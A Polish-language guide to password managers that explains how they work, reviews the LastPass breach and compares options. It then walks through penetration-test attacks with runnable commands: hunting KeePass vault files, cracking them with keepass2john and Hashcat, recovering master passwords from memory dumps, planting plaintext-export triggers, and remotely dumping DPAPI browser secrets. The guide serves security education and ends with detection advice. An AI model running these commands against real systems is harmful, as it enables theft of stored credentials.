---
title: "Menedżer haseł: czym jest, jak działa i czy jest bezpieczny"
description: "Menedżer haseł: czym jest, jak działa, czy jest bezpieczny i jak go wybrać. Potem prawdziwe ataki, od KeePass po Google Chrome, oraz kroki na start dziś."
image: /password-manager.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags: []
slug: menedzer-hasel
keyword: menedżer haseł
ai_label: translated
---
**Menedżer haseł** (ang. password manager) to program, który przechowuje wszystkie twoje hasła w zaszyfrowanym archiwum, tworzy nowe i wpisuje je na stronach za ciebie. Zapamiętujesz tylko jedno hasło, główne, a każde konto ma długie i inne. Dla prawie wszystkich jest to bezpieczne i dużo lepsze niż używanie wciąż tego samego hasła. Ma jednak wyraźną słabość: kto dostanie otwarte archiwum, dostaje wszystko. Tutaj znajdziesz, jak działa menedżer haseł, jak go wybrać i gdzie jest ten od Google. Potem część, której zwykle brakuje: jak atakuje się go w penetration teście (symulowanym, autoryzowanym ataku) i co to zmienia dla ciebie.

## Co to jest menedżer haseł i jak działa

Wyobraź sobie sejf z segregatorem: na każdej kartce jest strona, nazwa użytkownika i hasło. Sejf nazywa się *vault* (archiwum) i jest zaszyfrowanym plikiem. Otwiera się go tylko **hasłem głównym**, zwanym też *master password*.

Hasło główne nie jest używane wprost. Celowo powolna funkcja, zwana KDF (funkcja wyprowadzania klucza), zamienia je w klucz, który otwiera archiwum. Dla ciebie to ułamek sekundy. Dla kogoś, kto próbuje milionów haseł, ten ułamek powtarza się przy każdej próbie.

![Co się dzieje, kiedy wchodzisz na stronę](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDU4MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtUeSB8IE1lbmVkxbxlciBoYXNlxYIgfCBTdHJvbmEmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgSGFzxYJvIGfFgsOzd25lIGx1YiBvZGNpc2sgcGFsY2EmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgQXJjaGl3dW0gb3R3YXJ0ZSBuYSB0d29pbSB1cnrEhWR6ZW5pdSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDMgfCBPdHfDs3J6IHN0cm9uxJkgbG9nb3dhbmlhJnF1b3Q7LCAmcXVvdDsyICZndDsgMyB8IFRlbiBzYW0gYWRyZXM6IHdwaXN1amUgaGFzxYJvJnF1b3Q7LCAmcXVvdDshIDMgJmd0OyAyIHwgSW5ueSBhZHJlczogYnJhayBwcm9wb3p5Y2ppJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjU4MyIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTAwIiB4Mj0iMTAxLjMzMyIgeTI9IjU3MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDAiIHgyPSIyODAiIHkyPSI1NzEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjEwMCIgeDI9IjQ1OC42NjciIHkyPSI1NzEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI1MS41NTA3IiB5PSIxMTQiIHdpZHRoPSIyNzguMjMyIiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjEzNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gSGFzxYJvIGfFgsOzd25lIGx1YiBvZGNpc2s8L3RleHQ+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTU5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj5wYWxjYTwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjE4NiIgeDI9IjI3NiIgeTI9IjE4NiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMzYuNzIwNSIgeT0iMjEwIiB3aWR0aD0iMzA3Ljg5MiIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyMzIiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIEFyY2hpd3VtIG90d2FydGUgbmEgdHdvaW08L3RleHQ+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMjU1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj51cnrEhWR6ZW5pdTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjgyIiB4Mj0iMTA1LjMzMyIgeTI9IjI4MiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTQwLjQ5OSIgeT0iMzA2IiB3aWR0aD0iMjc5LjAwMiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMyOCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gT3R3w7NyeiBzdHJvbsSZIGxvZ293YW5pYTwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjM1NSIgeDI9IjQ1NC42NjciIHkyPSIzNTUiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIzNS4yMjUiIHk9IjM3OSIgd2lkdGg9IjI2OC4yMTciIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNDAxIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBUZW4gc2FtIGFkcmVzOiB3cGlzdWplPC90ZXh0PgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjQyNCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+aGFzxYJvPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSI0NTEiIHgyPSI0NTQuNjY3IiB5Mj0iNDUxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNjkuODkzIiB5PSI0NzUiIHdpZHRoPSIxOTguODgxIiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjQ5NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+NS4gSW5ueSBhZHJlczogYnJhazwvdGV4dD4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSI1MjAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPnByb3Bvenljamk8L3RleHQ+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI1NDciIHgyPSIyODQiIHkyPSI1NDciIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5UeTwvdGV4dD4KICA8cmVjdCB4PSIxOTguNjY3IiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+TWVuZWTFvGVyPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODEuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+aGFzZcWCPC90ZXh0PgogIDxyZWN0IHg9IjM3Ny4zMzMiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDU4LjY2NyIgeT0iNjkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPlN0cm9uYTwvdGV4dD4KPC9zdmc+Cg==)

Ostatni krok waży tyle samo co szyfrowanie. Program porównuje prawdziwy adres strony z zapisanym. Jeśli trafisz na dobrze zrobioną kopię, ty możesz się nabrać, a on zwykle nie zaproponuje nic. Ta cisza to ostrzeżenie: nie kopiuj hasła ręcznie.

Oprócz haseł może przechowywać [passkey](/pl/artykuly/passkey/) (klucze dostępu zastępujące hasło), karty, notatki i kody weryfikacyjne.

## Czy menedżer haseł jest bezpieczny?

Tak, dla większości osób. Brytyjskie centrum cyberbezpieczeństwa NCSC je zaleca i przyznaje też wady: to atrakcyjny cel, w przeszłości były udane ataki i będą kolejne.

Właściwe porównanie nie polega na doskonałości, tylko na tym, co robisz dziś:

| Sytuacja | Bez menedżera haseł | Z menedżerem haseł |
| --- | --- | --- |
| Strona, na której masz konto, zostaje zhakowana | Jeśli używałeś tego samego hasła, próbują tej pary wszędzie | Zmieniasz tylko jedno hasło |
| Trafiasz na fałszywą stronę logowania | Decydujesz na oko | Nie podpowiada hasła, bo adres jest inny |
| Na komputerze działa malware | Kradnie to, co wpisujesz, i to, co zapisuje przeglądarka | Może ukraść wszystko, gdy archiwum jest otwarte |
| Zapominasz hasło | Resetujesz je strona po stronie | Jeśli to hasło główne, ryzykujesz utratą archiwum |

Pierwszy wiersz to powód, żeby go użyć. Próbowanie ukradzionych haseł na innych stronach nazywa się credential stuffing i jest jednym z najtańszych ataków. Żeby sprawdzić, czy twoje hasła już krążą w sieci, służy [Have I Been Pwned](/pl/artykuly/have-i-been-pwned/).

Trzeci wiersz to prawdziwe ograniczenie. Żaden menedżer haseł nie uratuje cię na komputerze, który już jest zainfekowany.

### Kradzież archiwów LastPass w 2022 roku

To warto znać przed wyborem. 25 sierpnia 2022 LastPass ogłosił włamanie do środowiska deweloperskiego. 30 listopada ogłosił drugie, dużo poważniejsze: złodzieje wzięli zaszyfrowane kopie archiwów części klientów i inne dane osobowe.

Ukradzione zaszyfrowane archiwum nie otworzy się samo, ale można go atakować **bez limitu prób i tak, że nikt tego nie zauważy**. Według badaczy cytowanych przez KrebsOnSecurity wiele ofiar późniejszych kradzieży kryptowalut miało trzy wspólne cechy:

- słabe hasło główne;
- stare konto, chronione mniejszą liczbą iteracji (obrotów powolnej funkcji);
- frazę odzyskiwania portfela zapisaną w notatkach.

W marcu 2025 amerykańscy śledczy federalni napisali w dokumencie, że doszli do tego samego wniosku przy kradzieży na 150 milionów dolarów. LastPass odpowiedział, że nie ma ostatecznych dowodów na ten związek.

Ta lekcja dotyczy każdego produktu: archiwum może wyciec, więc **hasło główne musi wytrzymać samo**.

### Co zrobić, gdy zapomnę hasła głównego?

Zależy od produktu. Jeśli tylko ty masz klucz, pomoc techniczna nie otworzy archiwum. Zanim je wypełnisz, poszukaj opcji „odzyskiwanie” i przygotuj to, co oferuje: kod odzyskiwania, kontakt awaryjny, wydrukowaną kartkę. Trzymaj to pod kluczem, z dala od komputera.

## Menedżer haseł Google: gdzie go znaleźć

Menedżer haseł Google jest już w Chrome i na Androidzie, nic nie trzeba instalować. Jeśli Chrome zapytał „Zapisać hasło?” i kliknąłeś tak, już go używasz.

| Gdzie jesteś | Jak go otworzyć |
| --- | --- |
| W dowolnej przeglądarce | Wejdź na `passwords.google.com` i zaloguj się na swoje konto |
| Chrome na komputerze | Wpisz `chrome://password-manager/settings` w pasku adresu |
| Chrome na komputerze, z menu | Więcej, potem **Hasła i autouzupełnianie**, potem **Menedżer haseł Google** |
| Android | Ustawienia, Google, potem pozycja menedżera haseł. Ścieżka zależy od marki telefonu |

Stamtąd widzisz zapisane hasła, zmieniasz je, eksportujesz i uruchamiasz **Sprawdzanie haseł**, która wskazuje te, które wypłynęły w wycieku.

### Czy menedżer haseł Google jest bezpieczny?

Hasła są szyfrowane w drodze i na serwerach. W zwykłym trybie klucz jest jednak na twoim koncie Google: to Google go używa, gdy potrzebujesz haseł. Kto wejdzie na twoje konto, może dotrzeć do wszystkiego.

Dwa ustawienia robią różnicę:

1. **Weryfikacja dwuetapowa** na koncie Google, najlepiej z passkey albo kluczem fizycznym.
2. **Szyfrowanie na urządzeniu** (on-device) w ustawieniach menedżera. Klucz trzymasz ty, a Google nie odczyta haseł. Uwaga: po włączeniu [nie da się tego cofnąć](https://support.google.com/accounts/answer/11350823?hl=pl), a jeśli zgubisz klucz, możesz stracić też hasła.

### Do czego służy PIN Menedżera haseł Google

Chrome każe go utworzyć, gdy zapiszesz pierwszy passkey na komputerze lub iPhonie. Służy do używania passkey na nowym urządzeniu i do potwierdzenia, że to ty. To nie jest PIN karty SIM ani hasło do Google.

Jeśli go zapomniałeś, otwórz Chrome na urządzeniu, na którym już korzystałeś z menedżera, wejdź w jego ustawienia i wybierz **Zmień PIN Menedżera haseł Google**. Nikt nie poda ci starego. Jeśli nie odzyskasz PIN-u z żadnego urządzenia, zostaje tylko usunięcie passkey, które potem trzeba odtworzyć strona po stronie.

## Menedżer haseł w telefonie: iPhone, Android i Windows

Każdy system już jakiś ma. Na start wystarczą, pod warunkiem że telefon ma poważną blokadę ekranu.

- **iPhone, iPad i Mac**: od iOS 18 i macOS Sequoia jest aplikacja **Hasła**. Przechowuje hasła, passkey, Wi-Fi i kody weryfikacyjne i przenosi je między urządzeniami przez pęk kluczy iCloud. Na PC dostaniesz się do niej przez iCloud dla Windows.
- **Android**: jest menedżer Google. Na telefonach Galaxy znajdziesz też **Samsung Pass**, który odblokowuje się danymi biometrycznymi.
- **Windows**: Microsoft Password Manager jest w Edge i korzysta z konta Microsoft.

Jeśli masz iPhone i komputer z Windows albo używasz różnych przeglądarek, lepszy jest osobny program, który działa wszędzie.

## Jak wybrać najlepszy menedżer haseł dla siebie

Nie publikujemy rankingu: nie testowaliśmy wszystkich produktów, a lista „najlepszych” bez dowodów byłaby reklamą. Są jednak trzy rodziny i właściwą szybko się rozpoznaje.

| Typ | Przykłady | Dobry, gdy | Słaby punkt |
| --- | --- | --- | --- |
| W przeglądarce lub systemie | Google, Apple, Microsoft | Chcesz zacząć od razu i zostajesz w jednym ekosystemie | Wszystko zależy od tego konta |
| Osobny, z archiwum online | Bitwarden, 1Password, Proton Pass, Keeper, NordPass | Używasz różnych urządzeń albo dzielisz dostęp z rodziną i kolegami | Archiwum leży na serwerach firmy, którą można zhakować |
| Plik na twoim urządzeniu | KeePassXC, KeePass | Chcesz pełnej kontroli | Kopie i synchronizację robisz sam |

Potem zadaj te pytania na stronie producenta. Jeśli odpowiedzi nie ma, to już jest informacja:

1. Czy szyfrowanie odbywa się na moim urządzeniu i firma **nie może** odczytać archiwum?
2. Czy adresy stron i notatki też są zaszyfrowane, czy tylko hasła?
3. Jakiej KDF używa i z jakimi wartościami? **Argon2id** albo PBKDF2 z setkami tysięcy iteracji to dobre odpowiedzi. Czy stare konta są aktualizowane?
4. Czy jest weryfikacja dwuetapowa z passkey lub kluczem fizycznym?
5. Czy zewnętrzne audyty bezpieczeństwa są publikowane w całości?
6. Czy mogę wyeksportować wszystko i odejść?
7. Jak opisali ostatni incydent? Daty i szczegóły ważą więcej niż logo „bezpieczne”.

Te same pytania dotyczą Norton, Kaspersky, Avira i Bitdefender. To, że menedżer jest w pakiecie z antywirusem, jest wygodne, ale nie jest dowodem bezpieczeństwa.

### Darmowy menedżer haseł: które są warte uwagi

Darmowy nie znaczy gorszy. **KeePassXC** i **KeePass** są bezpłatne i mają otwarty kod. Menedżery Google, Apple i Microsoft nie wymagają abonamentu. Kilka usług online, w tym **Bitwarden**, ma plan darmowy: sprawdź na stronie, czy ogranicza liczbę urządzeń.

Pobieraj zawsze ze strony producenta lub z oficjalnego sklepu, wpisując adres ręcznie. Fałszywy menedżer haseł to najprostszy sposób, żeby oddać wszystkie hasła za jednym razem.

## Jak atakuje się menedżer haseł w penetration teście

Prawie nigdy nie łamie się szyfrowania. Szuka się zapomnianego archiwum, słabego hasła głównego albo już otwartego programu. Wszystko poniżej robi się tylko na własnych systemach albo z pisemną autoryzacją.

| Co mam w ręku | Droga | Co dostaję |
| --- | --- | --- |
| Sam plik `.kdbx` | keepass2john, potem John lub Hashcat | Hasło główne, jeśli jest słabe |
| Zrzut pamięci ze starym KeePass | CVE-2023-32784 | Hasło główne, oprócz pierwszego znaku |
| Zapis w profilu użytkownika | Triggery KeePass sprzed 2.54 | Eksport jawnym tekstem przy następnym otwarciu |
| Sesja użytkownika w Windows | Przeglądarka i DPAPI | Hasła i ciasteczka zapisane w przeglądarce |
| Tylko adres e-mail | Phishing | Hasło główne i sesja |

W katalogu MITRE ATT&CK to technika **T1555.005**, a ta od przeglądarek to T1555.003.

### Znajdowanie archiwów KeePass

KeePass to typowy przypadek w firmach, bo archiwum jest zwykłym plikiem: trafia do folderów udostępnionych, kopii zapasowych i załączników.

```bash
# Linux lub zamontowany udział: archiwa i pliki kluczy
find /mnt/share -type f \( -iname '*.kdbx' -o -iname '*.kdb' -o -iname '*.keyx' -o -iname '*.key' \) 2>/dev/null
```

```powershell
# Windows: archiwa, pliki kluczy i konfiguracja w folderach użytkowników
Get-ChildItem C:\Users -Recurse -Force -Include *.kdbx,*.kdb,*.keyx,KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-Object FullName, LastWriteTime
```

Zerknij przede wszystkim na `KeePass.config.xml`, w `AppData\Roaming\KeePass`: pamięta ostatnio otwarte archiwa i powiązany plik klucza. Pokazuje, gdzie szukać, nawet gdy archiwum leży na serwerze.

Mając konto administratora na maszynie, NetExec wykonuje to samo wyszukiwanie zdalnie:

```bash
# Szukaj procesu KeePass.exe i powiązanych plików
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_discover
```

Świeża data modyfikacji oznacza archiwum w użyciu. Stary plik, którego nikt nie ruszał od lat, może zawierać hasła, których nigdy nie zmieniono, więc i tak trzeba go sprawdzić.

### Łamanie pliku KeePass za pomocą keepass2john i Hashcat

Archiwum zawiera to, czego potrzeba do sprawdzenia hasła. `keepass2john`, dołączony do wersji Jumbo John the Ripper, wyciąga to w jednej linii:

```bash
# Od archiwum do linii do złamania
keepass2john Vault.kdbx > vault.hash
# Jeśli znalazłeś też plik klucza, dodaj go
keepass2john -k secret.keyx Vault.kdbx > vault.hash
# Pierwsza próba z listą słów
john --format=KeePass --wordlist=words.txt vault.hash
# Pokazuje wynik
john --show vault.hash
```

Stworzyliśmy archiwum testowe w KeePassXC z hasłem `autumn2024`. John znalazł je od razu:

```text
Loaded 1 password hash (KeePass [AES/Argon2 512/512 AVX512F])
Cost 1 (t (rounds)) is 1000000 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
autumn2024       (Vault)
```

Ważna jest linia `Cost 4`. Mówi, jaka KDF chroni archiwum, a od tego zależy narzędzie:

| Początek linii | Format | Hashcat |
| --- | --- | --- |
| `$keepass$*2*` | KDBX 3, KDF oparta na AES | Typ 13400 |
| `$keepass$*4*` z Argon2 | KDBX 4 | Typ 34300, w nowszych wersjach |
| `$keepass$*4*` z AES | KDBX 4 | Typ 34301, w nowszych wersjach |

```bash
# KDBX 3 z listą; --username pomija nazwę wstawioną przez keepass2john
hashcat -m 13400 --username vault.hash words.txt
# Słowo plus rok: spróbuj autumn2020, autumn2021 i tak dalej
hashcat -m 13400 --username vault.hash -a 6 base.txt '202?d'
```

Drugie polecenie znalazło `autumn2024`, wychodząc od pliku z dwoma słowami. Pora roku plus rok to nie jest hasło główne, nawet jeśli ma dziesięć znaków. Listy, reguły i maski są opisane w [przewodniku po Hashcat](/pl/artykuly/hashcat/).

Co może pójść źle:

- **`Salt-value exception` w Hashcat**: wersja 6.2.6 tak odpowiada na archiwum KDBX 4 z Argon2. Potrzebna jest nowsza wersja albo John, który w naszym teście je otworzył.
- **Brak wyniku mimo dobrego hasła**: archiwum używa pliku klucza. Bez `-k` nasz test się nie udał, z plikiem klucza się udał.
- **`john` nie zna formatu KeePass**: masz podstawową wersję z dystrybucji, a potrzebna jest Jumbo.

### Odczyt hasła głównego z pamięci za pomocą CVE-2023-32784

KeePass 2 do wersji 2.53.1 zostawiał w pamięci fragment tekstu za każdym znakiem wpisanym w pole hasła. Kto ma zrzut (kopię pamięci), odtwarza hasło główne, oprócz pierwszego znaku. Działa też przy zablokowanym archiwum, a czasem po zamknięciu programu. Nadają się zrzut procesu, `pagefile.sys`, `hiberfil.sys` albo cała pamięć RAM.

```powershell
# Potrzebny .NET; zrzut procesu można zrobić też z Menedżera zadań
git clone https://github.com/vdohney/keepass-password-dumper
cd keepass-password-dumper
dotnet run C:\Lab\KeePass.DMP
```

W wyniku patrz na znaki proponowane dla każdej pozycji: jeśli jest ich więcej niż jeden, użytkownik wpisał więcej niż jedno hasło. Pierwszy znak sprawdza się ręcznie. Nie działa, gdy hasło zostało wklejone, a KeePassXC nie jest tu zamieszany, bo to inny program. Błąd jest poprawiony w wersji 2.54. Żeby zdobyć i odczytać obraz RAM, jest przewodnik po Volatility 3.

### Nadużywanie triggerów KeePass

*Triggery* to automatyzacje: „kiedy otwieram archiwum, zrób to”. Przed 2.54 były w konfiguracji użytkownika. Kto mógł zapisać ten plik, dopisywał trigger eksportujący wszystko jawnym tekstem przy następnym otwarciu, bez znajomości hasła. To przypadek CVE-2023-24055, który producent kwestionuje: według niego ten, kto już może pisać w tym profilu, i tak wygrał.

```bash
# Ścieżka pochodzi z keepass_discover; CHECK mówi, czy złośliwy trigger już istnieje
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CHECK KEEPASS_CONFIG_PATH="$CONFIG"
# Wstawia trigger eksportu, tylko jeśli przewiduje to zlecenie
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=ADD KEEPASS_CONFIG_PATH="$CONFIG"
# Usuwa trigger i kasuje wyeksportowany plik
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CLEAN KEEPASS_CONFIG_PATH="$CONFIG"
```

Eksport to plik `export.xml` ze wszystkimi hasłami firmy w jawnym tekście, zwykle w `C:\Users\Public`. Nie zostawiaj go tam ani na minutę: ustal wcześniej, gdzie go położyć, i zawsze kończ `CLEAN`.

Od 2.54 triggery działają tylko wtedy, gdy są w pliku konfiguracyjnym narzuconym przez administratora. Jeśli użytkownik nie może pisać w folderze programu, ta droga jest zamknięta.

### Hasła zapisane w przeglądarce i DPAPI

W Windows przeglądarki oparte na Chromium chronią hasła przez DPAPI, usługę Windows szyfrującą sekrety kluczem użytkownika. Ograniczenie wynika z jej logiki: program uruchomiony **przez tego użytkownika** może poprosić Windows o odszyfrowanie ich.

```bash
# Sekrety chronione przez DPAPI na zdalnej maszynie, w tym przeglądarki
nxc smb "$TARGET" -u "$USER" -p "$PASS" --dpapi
```

Potrzebne są uprawnienia lokalnego administratora. W wyniku szukaj najpierw dostępów do VPN, poczty i paneli administracyjnych. Z sesji użytkownika to samo robi się przez SharpDPAPI i jego SharpChrome.

Od Chrome 127 jest dodatkowa ochrona, **App-Bound Encryption**: usługa z uprawnieniami systemowymi sprawdza, który program prosi o dane. Zaczęło się od ciasteczek. Nie uniemożliwia kradzieży, ale zmusza malware do zdobycia wysokich uprawnień albo do wstrzyknięcia się w Chrome, czyli do rzucenia się w oczy.

### Infostealer: najczęstsza kradzież

*Infostealer* to malware, które w kilka sekund zbiera hasła z przeglądarki, ciasteczka, portfele i ciekawe pliki, i wysyła je temu, kto go kontroluje. Przychodzi z pirackim oprogramowaniem, fałszywymi aktualizacjami i stronami, które każą wkleić polecenie.

Przy osobnym menedżerze **zablokowanym** trafia na zaszyfrowane archiwum. Przy otwartym archiwum albo przy keyloggerze, który zapisuje hasło główne, ochrona przepada. Dlatego automatyczna blokada waży tyle samo co szyfrowanie. A ukradzione ciasteczka otwierają konta bez pytania. Po infekcji trzeba zamknąć też sesje.

### Phishing hasła głównego

Strona kopiuje logowanie usługi i prosi o hasło główne i kod. Przynęta to niemal zawsze alarm: „archiwum naruszone, sprawdź natychmiast”. Przy [proxy](/pl/artykuly/proxy/) takim jak Evilginx napastnik przekazuje dane prawdziwej stronie i zatrzymuje sesję, nawet gdy jest kod sześciocyfrowy.

W autoryzowanym teście mierzy się, ile osób zgłasza wiadomość, a wpisane hasła nie są przechowywane. Obrona to jedna zasada: hasło główne wpisuje się tylko w aplikacji lub rozszerzeniu, nigdy na stronie otwartej z linku. Passkey i klucze fizyczne zatrzymują ten atak, bo są związane z prawdziwym adresem. Inne schematy są w przewodniku o phishingu.

### Clickjacking rozszerzeń

W 2025 roku badacz Marek Tóth pokazał, że złośliwa strona może ukryć okienko, które rozszerzenie wstawia na stronę. Myślisz, że zamykasz komunikat o ciasteczkach, a potwierdzasz wypełnienie danych. Biuletyn VU#516608 CERT/CC potwierdza problem dla kilku produktów: zaleca aktualizację przeglądarki i rozszerzenia, a w razie potrzeby ograniczenie automatycznego wypełniania.

Podstawa ataku jest ta sama co w klasycznym clickjackingu. Tutaj jednak okienko jest częścią strony, więc zabezpieczenia przed iframe nie wystarczają.

## Jak wykryć atak na menedżer haseł

Przydatny sygnał jest zwykle ten sam: obcy program dotyka archiwum, konfiguracji albo procesu.

| Czego szukać | Gdzie | Dlaczego |
| --- | --- | --- |
| Proces otwierający `KeePass.exe`, by czytać jego pamięć | Sysmon, zdarzenie 10 | Zrzut lub wyciągnięcie klucza |
| Tworzenie `.kdbx`, `.dmp` lub `export.xml` w nietypowych folderach | Sysmon, zdarzenie 11 | Kopia archiwum albo eksport |
| Wyszukiwanie `*.kdbx` z wiersza poleceń | Sysmon, zdarzenie 1 | Polowanie na archiwa |
